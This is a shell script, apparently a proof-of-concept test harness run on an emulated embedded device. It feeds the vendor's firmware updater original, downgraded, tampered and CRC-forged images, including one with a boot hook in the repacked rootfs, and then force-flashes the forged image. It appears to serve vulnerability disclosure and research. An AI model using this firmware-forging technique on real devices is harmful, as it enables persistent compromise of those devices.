#!/bin/sh
export PATH=/b11:/bin:/sbin:/usr/bin:/usr/sbin:/program/bin
export LD_LIBRARY_PATH=/lib:/program/lib
n=0
while [ ! -e /tmp/eqtest ] && [ "$n" -lt 60 ]; do sleep 1; n=$((n+1)); done
sleep 3
echo "=== B11-21 POC BEGIN ==="
echo "### [0] emulated device"
echo "kernel: $(uname -srvm)"
echo "PID 1: $(cat /proc/1/comm)   board_type: $(cat /proc/board_type)"
echo "local /.version: $(awk 'NR<4{printf "%s; ", $0}' /.version)"
echo "mongoose pid: $(pidof mongoose)   listen: $(netstat -ln | grep ':80 ')"
echo "### [1] updater under test (vendor binary, unmodified)"
ls -l /usr/bin/update; md5sum /usr/bin/update
show() {
    echo "md5: $(md5sum /tmp/Program.bin)"
    echo "header: $(grep -a -m1 -o 'GNVR[^$]*\$[^$]*\$[^$]*\$[^$]*' /tmp/Program.bin)"
}
echo "### [A] ORIGINAL image as shipped"
cp /b11/Program.bin /tmp/Program.bin; show
update -local /tmp -check; echo "[exit=$?]"
echo "### [A2] original payload, version strings in header LOWERED (...45), CRC field untouched (downgrade test)"
tail -c +65 /b11/Program.bin > /tmp/tail.bin; cat /b11/hdr_old.bin /tmp/tail.bin > /tmp/Program.bin; rm -f /tmp/tail.bin; show
update -local /tmp -check; echo "[exit=$?]"
echo "### [B] CONTROL: original payload untouched, version strings in header raised, CRC field untouched"
tail -c +65 /b11/Program.bin > /tmp/tail.bin; cat /b11/hdr_stale.bin /tmp/tail.bin > /tmp/Program.bin; rm -f /tmp/tail.bin; show
update -local /tmp -check; echo "[exit=$?]"
echo "### [C] TAMPERED: 38 payload bytes changed (activex.img Surveillance.exe), CRC field left stale"
tail -c +65 /b11/Program.forged.bin > /tmp/tail.bin; cat /b11/hdr_stale.bin /tmp/tail.bin > /tmp/Program.bin; rm -f /tmp/tail.bin; show
update -local /tmp -check; echo "[exit=$?]"
echo "### [D] FORGED: same 38 payload bytes changed, CRC field recomputed by poc/forge_b11_21.py"
cp /b11/Program.forged.bin /tmp/Program.bin; show
update -local /tmp -check; echo "[exit=$?]"
echo "### [F] FORGED-2: rootfs inside program.img repacked with a boot hook (poc/forge_rootfs_b11_21.py), CRC field recomputed"
cp /b11/Program.forged_rootfs.bin /tmp/Program.bin; show
update -local /tmp -check; echo "[exit=$?]"
echo "=== B11-21 CHECK END ==="
( sleep 100; poweroff -f ) &
echo "### [E] flash stage: command main-cgi runs after 'check Program.bin success' (image F)"
update -local /tmp all -force; echo "[exit=$?]"
echo "=== B11-21 POC END ==="
sleep 1
poweroff -f
